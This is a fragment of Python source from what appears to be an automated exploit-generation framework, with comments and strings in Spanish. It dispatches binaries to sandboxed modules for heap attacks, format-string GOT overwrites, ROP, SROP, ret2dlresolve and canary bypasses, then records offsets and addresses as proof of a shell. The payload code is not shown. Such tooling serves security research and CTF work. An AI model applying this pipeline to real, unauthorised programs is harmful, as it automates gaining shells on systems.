    p = {}
    m = _re_cv.search(r"off=(\d+)", detail or "")
    if m: p["offset"] = int(m.group(1))
    m = _re_cv.search(r"base=(0x[0-9a-fA-F]+)", detail or "")
    if m: p["base"] = m.group(1)
    m = _re_cv.search(r"strategy=([\w\-]+)", detail or "")
    if m: p["strategy"] = m.group(1)
    return p


def _verify_chain(binary: str, kind: str, facts: dict, lang: str):
    """Verifica la cadena EJECUTANDOLA en el sandbox con el verificador adecuado segun el tipo y
    las protecciones (PIE-aware, con fallback a ret2libc-con-leak). Devuelve (texto, verified, proof).
    proof = {strategy, offset, base, win, marker, output}. Nunca lanza."""
    es = lang == "es"
    pie = facts.get("pie") is True
    OK = "VERIFICADA" if es else "VERIFIED"
    NO = "no verificada" if es else "not verified"
    try:
        if kind == "uaf_tcache":
            from .autoheap import autoheap_shell
            r = autoheap_shell(binary)
            v = bool(r.get("verified"))
            detail = r.get("detail", "") or ""
            proof = {"strategy": "tcache-poison free@GOT=win", "marker": "BINORACLE_PWNED",
                     "output": (r.get("output", "") or "")[-300:]}
            for key in ("key", "free_got", "win"):
                m = _re_cv.search(rf"{key}=(0x[0-9a-fA-F]+)", detail)
                if m:
                    proof[key] = m.group(1)
            return ((f"{OK} (tcache poisoning: free@GOT sobrescrito con win(), shell en sandbox)" if v
                     else f"{NO}: {r.get('note', '')}"), v, proof if v else {})
        if kind == "wow_got":
            from .autowow import autowow_shell
            r = autowow_shell(binary)
            v = bool(r.get("verified"))
            detail = r.get("detail", "") or ""
            proof = {"strategy": "write-what-where GOT=win", "marker": "BINORACLE_PWNED",
                     "output": (r.get("output", "") or "")[-300:]}
            for key in ("table", "win"):
                m = _re_cv.search(rf"{key}=(0x[0-9a-fA-F]+)", detail)
                if m:
                    proof[key] = m.group(1)
            m = _re_cv.search(r"idx=(-?\d+)", detail)
            if m:
                proof["offset"] = int(m.group(1))
            return ((f"{OK} (write-what-where: GOT sobrescrito con win(), shell en sandbox)" if v
                     else f"{NO}: {r.get('note', '')}"), v, proof if v else {})
        if kind == "fmt_got":
            from .autofmt import autofmt
            r = autofmt(binary)
            v = bool(r.get("verified"))
            detail = r.get("detail", "") or ""
            proof = {"strategy": "format-string printf@GOT=system", "marker": "BINORACLE_FMT_PWNED",
                     "output": (r.get("output", "") or "")[-300:]}
            for key in ("system", "printf_got"):
                m = _re_cv.search(rf"{key}=(0x[0-9a-fA-F]+)", detail)
                if m:
                    proof[key.replace("printf_got", "got")] = m.group(1)
            m = _re_cv.search(r"offset=(\d+)", detail)
            if m:
                proof["offset"] = int(m.group(1))
            return ((f"{OK} (format-string: printf@GOT sobrescrito con system, shell en sandbox)" if v
                     else f"{NO}: {r.get('note', '')}"), v, proof if v else {})
        if kind == "uaf_fnptr":
            from .autouaf import autouaf_shell
            r = autouaf_shell(binary)
            v = bool(r.get("verified"))
            detail = r.get("detail", "") or ""
            proof = {"strategy": "UAF (reutilizacion de chunk) funcptr=win", "marker": "BINORACLE_PWNED",
                     "output": (r.get("output", "") or "")[-300:]}
            m = _re_cv.search(r"win=(0x[0-9a-fA-F]+)", detail)
            if m:
                proof["win"] = m.group(1)
            m = _re_cv.search(r"size=(\d+)", detail)
            if m:
                proof["size"] = int(m.group(1))
            return ((f"{OK} (UAF: puntero a funcion reciclado con win(), shell en sandbox)" if v
                     else f"{NO}: {r.get('note', '')}"), v, proof if v else {})
        if kind == "tcache_dup":
            from .autotcachedup import autotcachedup_shell
            r = autotcachedup_shell(binary)
            v = bool(r.get("verified"))
            detail = r.get("detail", "") or ""
            proof = {"strategy": "tcache dup GOT=system", "marker": "BINORACLE_PWNED",
                     "output": (r.get("output", "") or "")[-300:]}
            m = _re_cv.search(r"got=(\w+)\((0x[0-9a-fA-F]+)\)", detail)
            if m:
                proof["got_symbol"] = m.group(1)
                proof["got"] = m.group(2)
            m = _re_cv.search(r"system=(0x[0-9a-fA-F]+)", detail)
            if m:
                proof["system"] = m.group(1)
            return ((f"{OK} (tcache dup: GOT sobrescrito con system, shell en sandbox)" if v
                     else f"{NO}: {r.get('note', '')}"), v, proof if v else {})
        if kind in ("hof", "hos", "hoe", "botcake", "largebin", "stash", "hoc", "unlink", "fastdup", "homind", "fsop"):
            _HEAP_VERIFY = {
                "hof": ("autohof", "autohof", "house-of-force (top-chunk -> alloc arbitraria -> win)"),
                "hos": ("autohos", "autohos", "house-of-spirit (chunk falso en tcache real -> win)"),
                "hoe": ("autohoe", "autohoe", "house-of-einherjar (consolidacion hacia atras -> win)"),
                "botcake": ("autobotcake", "autobotcake", "house-of-botcake (doble-free via unsorted -> overlap -> win)"),
                "largebin": ("autolargebin", "autolargebin", "largebin attack (escritura de insercion -> win)"),
                "stash": ("autostash", "autostash", "tcache stashing unlink (stash smallbin->tcache -> win)"),
                "hoc": ("autohoc", "autohoc", "house-of-corrosion (global_max_fast -> fastbin index write -> win)"),
                "unlink": ("autounsafeunlink", "autounsafeunlink", "unsafe-unlink (unlink write + 2.3.4+ bypass -> win)"),
                "fastdup": ("autofastbindup", "autofastbindup", "fastbin-dup clasico (doble-free -> fd poison -> win)"),
                "homind": ("autohomind", "autohomind", "house-of-mind (arena forjada -> fastbin insertion write -> win)"),
                "fsop": ("autoiofile", "autoiofile", "IO_FILE/FSOP (vtable hijack -> __overflow -> win)"),
            }
            mod, fn, strat = _HEAP_VERIFY[kind]
            run = getattr(__import__(f"binoracle.workflows.{mod}", fromlist=[fn]), fn)
            r = run(binary)
            v = bool(r.get("verified"))
            detail = r.get("detail", "") or ""
            proof = {"strategy": strat, "marker": f"BINORACLE_{kind.upper()}_PWNED",
                     "output": (r.get("output", "") or "")[-300:]}
            for key in ("win", "handler", "slot", "hobj", "hook", "a", "heap"):
                m = _re_cv.search(rf"\b{key}=(0x[0-9a-fA-F]+)", detail)
                if m:
                    proof[key] = m.group(1)
            return ((f"{OK} ({strat}, shell en sandbox)" if v
                     else f"{NO}: {r.get('note', '')}"), v, proof if v else {})
        if kind == "ret2libc_leak":
            from .autolibc import autolibc
            r = autolibc(binary, run=True)
            v = bool(r.get("verified"))
            proof = {"strategy": "ret2libc+leak (2 etapas)", "marker": "BINORACLE_LIBC_PWNED",
                     "output": (r.get("output", "") or "")[-300:]}
            for key in ("off", "leak", "base", "system"):
                m = _re_cv.search(rf"{key}=(0x[0-9a-fA-F]+|\d+)", r.get("detail", "") or "")
                if m:
                    proof["offset" if key == "off" else key] = m.group(1)
            return ((f"{OK} (ret2libc con fuga de libc: base={proof.get('base')}, shell en sandbox)" if v
                     else f"{NO}: {r.get('note', '')}"), v, proof if v else {})
        if kind == "csu":
            from .autocsu import autocsu
            r = autocsu(binary)
            v = bool(r.get("verified"))
            detail = r.get("detail", "") or ""
            proof = {"strategy": "ret2csu (__libc_csu_init -> call con args controlados)",
                     "marker": "BINORACLE_CSU_PWNED", "output": (r.get("output", "") or "")[-300:]}
            for key in ("g1", "g2", "fnptr"):
                m = _re_cv.search(rf"{key}=(0x[0-9a-fA-F]+)", detail)
                if m:
                    proof[key] = m.group(1)
            m = _re_cv.search(r"off=(\d+)", detail)
            if m:
                proof["offset"] = int(m.group(1))
            return ((f"{OK} (ret2csu: rdi/rsi/rdx controlados via __libc_csu_init -> call, shell en sandbox)" if v
                     else f"{NO}: {r.get('note', '')}"), v, proof if v else {})
        if kind == "srop":
            from .autosrop import autosrop
            r = autosrop(binary)
            v = bool(r.get("verified"))
            detail = r.get("detail", "") or ""
            proof = {"strategy": "SROP (sigreturn -> execve)", "marker": "BINORACLE_SROP_PWNED",
                     "output": (r.get("output", "") or "")[-300:]}
            for key in ("syscall", "binsh"):
                m = _re_cv.search(rf"{key}=(0x[0-9a-fA-F]+)", detail)
                if m:
                    proof[key] = m.group(1)
            m = _re_cv.search(r"off=(\d+)", detail)
            if m:
                proof["offset"] = int(m.group(1))
            return ((f"{OK} (SROP: rt_sigreturn restaura el frame forjado -> execve('/bin/sh'), shell en sandbox)" if v
                     else f"{NO}: {r.get('note', '')}"), v, proof if v else {})
        if kind == "dlresolve":
            from .autodlresolve import autodlresolve
            r = autodlresolve(binary)
            v = bool(r.get("verified"))
            detail = r.get("detail", "") or ""
            proof = {"strategy": "ret2dlresolve (shell sin leak de libc)", "marker": "BINORACLE_DLR_PWNED",
                     "output": (r.get("output", "") or "")[-300:]}
            m = _re_cv.search(r"data=(0x[0-9a-fA-F]+)", detail)
            if m:
                proof["data_addr"] = m.group(1)
            m = _re_cv.search(r"off=(\d+)", detail)
            if m:
                proof["offset"] = int(m.group(1))
            return ((f"{OK} (ret2dlresolve: resolver dinamico forjado -> system('/bin/sh'), shell en sandbox)" if v
                     else f"{NO}: {r.get('note', '')}"), v, proof if v else {})
        if kind == "canary":
            from .autocanary import autocanary
            r = autocanary(binary)
            v = bool(r.get("verified"))
            detail = r.get("detail", "") or ""
            proof = {"strategy": "canary leak (%s) -> rewrite -> overflow -> win()",
                     "marker": "BINORACLE_PWNED", "output": (r.get("output", "") or "")[-300:]}
            for key in ("canary", "win"):
                m = _re_cv.search(rf"{key}=(0x[0-9a-fA-F]+)", detail)
                if m:
                    proof[key] = m.group(1)
            # Bug real encontrado en vivo generando un dataset de entrenamiento: "offset" aqui se
            # guardaba como el `bufsz` crudo (la salida de autocanary() reporta "bufsz=72
            # rbpgap=8 ..."), no la distancia real al puntero de retorno -- un script pwntools
            # renderizado con `flat({OFFSET: payload})` usando bufsz solo sobreescribe hasta el
            # borde del RBP guardado, nunca llega a la direccion de retorno (confirmado en vivo:
            # el payload del ret2libc nunca se ejecutaba). En x86-64, con el prologo estandar
            # (push rbp; mov rbp,rsp), la distancia real es bufsz + rbpgap + 8 (el propio RBP
            # guardado) -- se guarda bajo "offset" (lo que todo renderizador de script espera) Y
            # el bufsz crudo se conserva aparte por si algun consumidor lo necesita.
            m_bufsz = _re_cv.search(r"bufsz=(\d+)", detail)
            m_gap = _re_cv.search(r"rbpgap=(\d+)", detail)
            m_align = _re_cv.search(r"align=(\w+)", detail)
            if m_bufsz:
                proof["bufsz"] = int(m_bufsz.group(1))
                proof["rbpgap"] = int(m_gap.group(1)) if m_gap else 8
                proof["align"] = m_align.group(1) if m_align else "none"
                proof["offset"] = proof["bufsz"] + proof["rbpgap"] + 8
            return ((f"{OK} (canary filtrado via %s y reescrito, overflow -> win(), shell en sandbox)" if v
                     else f"{NO}: {r.get('note', '')}"), v, proof if v else {})
        if kind == "ret2win":
            if pie:
                from .autopie import autopie_ret2win
                r = autopie_ret2win(binary, run=True)
                v = bool(r.get("verified"))
                proof = _proof_from_pie(r.get("detail", ""))
                proof.update({"win": hex(facts["win"]) if facts.get("win") else None,
                              "marker": "BINORACLE_PWNED", "output": (r.get("output") or "")[-300:]})
                proof.setdefault("strategy", "ret2win-pie")
                return ((f"{OK} (ret2win PIE, base resuelta en sandbox)" if v
                         else f"{NO}: {r.get('note','')}"), v, proof if v else {})
            from .autopoc import autopoc
            r = autopoc(binary, run=True)
            v = bool(getattr(r, "verified", False))
            proof = {"strategy": "ret2win", "offset": getattr(r, "offset", None),
                     "win": hex(r.win) if getattr(r, "win", None) else None,
                     "marker": "BINORACLE_PWNED", "output": (getattr(r, "run_output", "") or "")[-300:]}
            return ((f"{OK} (shell en sandbox, offset={proof['offset']}, win={proof['win']})" if v
                     else (f"construida; {NO} en sandbox" if es else f"built; {NO} in sandbox")),
                    v, proof if v else {})
        else:  # ret2libc / execve
            if pie:
                from .autopie import autopie_rop
                r = autopie_rop(binary, run=True)
                v = bool(r.get("verified"))
                proof = _proof_from_pie(r.get("detail", ""))
                proof.update({"marker": "BINORACLE_PWNED", "output": (r.get("output") or "")[-300:]})
                proof.setdefault("strategy", "rop-pie")
                return ((f"{OK} (ROP PIE, base resuelta, offset={proof.get('offset')})" if v
                         else f"{NO}: {r.get('note','')}"), v, proof if v else {})
            from .autopoc import autorop
            r = autorop(binary, run=True)
            v = bool(r.get("verified"))
            if not v and facts.get("system") is None:   # binario dinamico sin system: prueba leak
                try:
                    from .autolibc import autolibc
                    rl = autolibc(binary, run=True)
                    if rl.get("verified"):
                        proof = {"strategy": "ret2libc+leak", "offset": rl.get("offset"),
                                 "marker": "BINORACLE_PWNED", "output": (rl.get("output") or "")[-300:]}
                        return f"{OK} (ret2libc con leak de libc, shell en sandbox)", True, proof
                except Exception:
                    pass
            proof = {"strategy": r.get("strategy", "rop"), "offset": r.get("offset"),
                     "marker": "BINORACLE_PWNED", "output": (r.get("run_output") or "")[-300:]}
            return ((f"{OK} ({proof['strategy']}, offset={proof['offset']})" if v
                     else (f"{NO}: " + (r.get('note', '') or ''))), v, proof if v else {})
    except Exception as e:
        return ((f"no simulada ({e.__class__.__name__})" if es
                 else f"not simulated ({e.__class__.__name__})"), False, {})
